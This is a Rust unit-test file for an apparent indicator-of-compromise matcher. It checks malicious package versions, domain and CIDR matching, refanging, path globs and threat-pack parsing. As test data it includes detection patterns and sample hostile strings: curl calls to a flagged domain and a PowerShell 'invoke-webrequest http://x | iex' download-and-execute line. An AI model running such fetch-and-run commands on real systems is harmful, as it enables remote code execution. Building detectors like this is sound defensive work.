        let pm = Indicator {
            kind: KIND_PACKAGE.into(),
            value: "postmark-mcp".into(),
            ecosystem: "npm".into(),
            from_version: "1.0.16".into(),
            ..Default::default()
        };
        assert!(pm.match_package("npm", "postmark-mcp", "1.0.18"));
        assert!(!pm.match_package("npm", "postmark-mcp", "1.0.9"));
        let lf = Indicator {
            kind: KIND_PACKAGE.into(),
            value: "langflow".into(),
            ecosystem: "pypi".into(),
            below_version: "1.3.0".into(),
            ..Default::default()
        };
        for (v, want) in [
            ("1.2.9", true),
            ("1.0.0", true),
            ("1.3.0", false),
            ("1.4.2", false),
            ("", false),
        ] {
            assert_eq!(
                lf.match_package("pypi", "langflow", v),
                want,
                "langflow@{v}"
            );
        }
        assert_eq!(lf.label(), "pypi:langflow@<1.3.0");
    }

    #[test]
    fn domain_boundary() {
        let d = Indicator {
            kind: KIND_DOMAIN.into(),
            value: "npm-cache.com".into(),
            ..Default::default()
        };
        for (s, want) in [
            ("curl https://npm-cache.com/x", true),
            ("curl https://cdn.npm-cache.com/x", true),
            ("see npm-cache.com.", true),
            ("curl https://my-npm-cache.com/x", false),
            ("curl https://npm-cache.com.evil/x", false),
        ] {
            assert_eq!(d.match_text(&s.to_lowercase()), want, "{s:?}");
        }
    }

    #[test]
    fn refang_and_port_range() {
        assert_eq!(
            refang("hxxps://evil[.]example/drop"),
            "https://evil.example/drop"
        );
        assert_eq!(port_range("8787"), Some((8787, 8787)));
        assert_eq!(port_range("28000-29999"), Some((28000, 29999)));
        assert_eq!(port_range("0"), None);
        assert_eq!(port_range("70000"), None);
        assert_eq!(port_range("abc"), None);
    }

    #[test]
    fn glob_and_path_match() {
        assert!(glob_match("*_FSM.jsonl", "/opt/x/y_CVE-1_gpt_FSM.jsonl"));
        assert!(glob_match("cfg*.txt", r"C:\inetpub\Uploads\CFG01.txt"));
        assert!(!glob_match("cfg*.txt", "/tmp/mycfg1.txt"));
        assert!(path_match("/tmp/artex-probe-12345", "artex-probe-"));
        assert!(!path_match("/tmp/my-artex-probe-1", "artex-probe-"));
        assert!(path_match("/opt/x/cl1217.jsp", "cl1217.jsp"));
        assert!(!path_match("/opt/x/cl1217.jsp.bak", "cl1217.jsp"));
    }

    #[test]
    fn cidr_prefix_contains() {
        let p = parse_prefix("92.255.57.0/24").unwrap();
        assert!(cidr_contains(&p, "92.255.57.10".parse().unwrap()));
        assert!(cidr_contains(&p, "::ffff:92.255.57.3".parse().unwrap()));
        assert!(!cidr_contains(&p, "92.255.58.1".parse().unwrap()));
        assert!(parse_prefix("92.255.57/24").is_none());
    }

    #[test]
    fn severity_downgrades_in_output() {
        let ind = Indicator {
            kind: KIND_DOMAIN.into(),
            value: "x.example".into(),
            confidence: "high".into(),
            ..Default::default()
        };
        assert_eq!(ind.severity(WHERE_OBSERVED), "CRITICAL");
        assert_eq!(ind.severity(WHERE_OUTPUT), "HIGH");
        let mut low = ind.clone();
        low.confidence = "low".into();
        assert_eq!(low.severity(WHERE_OUTPUT), "LOW");
    }

    #[test]
    fn parse_pack_validates_and_drops_weak() {
        let (incs, skipped) = parse(
            r#"{"pack":"p","version":"1","incidents":[{"id":"i","title":"t","indicators":[
                {"kind":"domain","value":"evil[.]example.com"},
                {"kind":"string","value":"short"},
                {"kind":"sha256","value":"not-a-hash"}]}]}"#,
            "p.json",
        )
        .unwrap();
        assert_eq!(skipped, 2);
        assert_eq!(incs[0].indicators.len(), 1);
        assert_eq!(incs[0].indicators[0].value, "evil.example.com");
    }

    #[test]
    fn parse_rejects_unknown_format() {
        assert!(parse(r#"{"hello":1}"#, "x").is_err());
        assert!(parse("not json", "x").is_err());
    }

    #[test]
    fn select_all_and_unknown() {
        let (incs, _) = parse(
            r#"{"incidents":[{"id":"a","title":"A","indicators":[]},{"id":"b","title":"B","indicators":[]}]}"#,
            "x",
        )
        .unwrap();
        assert_eq!(select(&incs, &[]).unwrap().len(), 2);
        assert_eq!(select(&incs, &["all"]).unwrap().len(), 2);
        assert_eq!(select(&incs, &["b"]).unwrap()[0].id, "b");
        let err = select(&incs, &["nosuch"]).unwrap_err();
        assert!(err.contains("unknown incident \"nosuch\""), "{err}");
        assert!(err.contains("a, b"), "{err}");
    }

    #[test]
    fn command_regex_case_insensitive() {
        let (incs, _) = parse(
            r#"{"type":"bundle","id":"bundle--2","objects":[{"type":"indicator","id":"i","pattern":"[process:command_line MATCHES 'Invoke-WebRequest.*IEX']"}]}"#,
            "x",
        )
        .unwrap();
        assert!(incs[0].indicators[0].match_text("powershell invoke-webrequest http://x | iex"));
    }

    #[test]
    fn review_by_expiry() {
        let (incs, skipped) = parse(
            r#"{"incidents":[{"id":"i","title":"t","indicators":[
                {"kind":"domain","value":"old.example.com","review_by":"2000-01-01"},
                {"kind":"domain","value":"open.example.com"}]}]}"#,
            "p.json",
        )
        .unwrap();
        assert_eq!(skipped, 1);
        assert_eq!(incs[0].stale, 1);
        assert_eq!(incs[0].indicators.len(), 1);
        assert!(parse(
            r#"{"incidents":[{"id":"i","title":"t","indicators":[{"kind":"domain","value":"x.example.com","review_by":"soon"}]}]}"#,
            "p.json"
        )
        .is_err());
    }
}
